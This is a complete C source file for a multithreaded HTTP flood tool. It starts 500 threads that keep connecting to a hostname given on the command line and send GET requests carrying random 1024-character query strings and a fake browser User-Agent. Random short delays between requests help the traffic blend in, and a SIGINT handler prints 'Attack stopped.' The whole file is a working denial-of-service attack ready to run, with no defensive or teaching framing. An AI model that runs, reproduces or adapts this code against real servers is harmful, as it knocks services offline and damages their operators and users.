#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <unistd.h>
#include <pthread.h>
#include <netdb.h>
#include <time.h>
#include <signal.h>

#define DEFAULT_PORT "80"
#define NUM_THREADS 500
#define PAYLOAD_SIZE 1024

volatile sig_atomic_t running = 1;

void sigint_handler(int signum) {
    running = 0;
    printf("\nAttack stopped.\n");
}

char *generate_random_payload() {
    char *payload = (char *)malloc(PAYLOAD_SIZE + 1);
    if (!payload) {
        perror("Memory allocation failed");
        exit(1);
    }
    const char charset[] = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    for (int i = 0; i < PAYLOAD_SIZE; i++) {
        payload[i] = charset[rand() % (sizeof(charset) - 1)];
    }
    payload[PAYLOAD_SIZE] = '\0';
    return payload;
}

void *attack_thread(void *arg) {
    char *hostname = (char *)arg;
    struct addrinfo hints, *res;
    int sock;
    char *payload;
    char request[2048];

    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;

    while (running) {
        if (getaddrinfo(hostname, DEFAULT_PORT, &hints, &res) != 0) {
            continue;
        }

        sock = socket(res->ai_family, res->ai_socktype, res->ai_protocol);
        if (sock < 0) {
            freeaddrinfo(res);
            continue;
        }

        if (connect(sock, res->ai_addr, res->ai_addrlen) < 0) {
            close(sock);
            freeaddrinfo(res);
            continue;
        }

        payload = generate_random_payload();
        snprintf(request, sizeof(request),
                 "GET /?%s HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\nUser-Agent: Mozilla/5.0\r\n\r\n",
                 payload, hostname);

        send(sock, request, strlen(request), 0);

        free(payload);
        close(sock);
        freeaddrinfo(res);
        usleep(rand() % 10000);
    }

    free(hostname); // Free copied hostname
    return NULL;
}

int main(int argc, char *argv[]) {
    if (argc != 2) {
        fprintf(stderr, "Usage: %s <hostname>\n", argv[0]);
        return 1;
    }

    srand(time(NULL));
    pthread_t threads[NUM_THREADS];
    signal(SIGINT, sigint_handler);

    for (int i = 0; i < NUM_THREADS; i++) {
        char *hostname_copy = strdup(argv[1]);
        if (!hostname_copy) {
            perror("strdup failed");
            return 1;
        }

        if (pthread_create(&threads[i], NULL, attack_thread, hostname_copy) != 0) {
            perror("Thread creation failed");
            free(hostname_copy);
            return 1;
        }
    }

    for (int i = 0; i < NUM_THREADS; i++) {
        pthread_join(threads[i], NULL);
    }

    return 0;
}
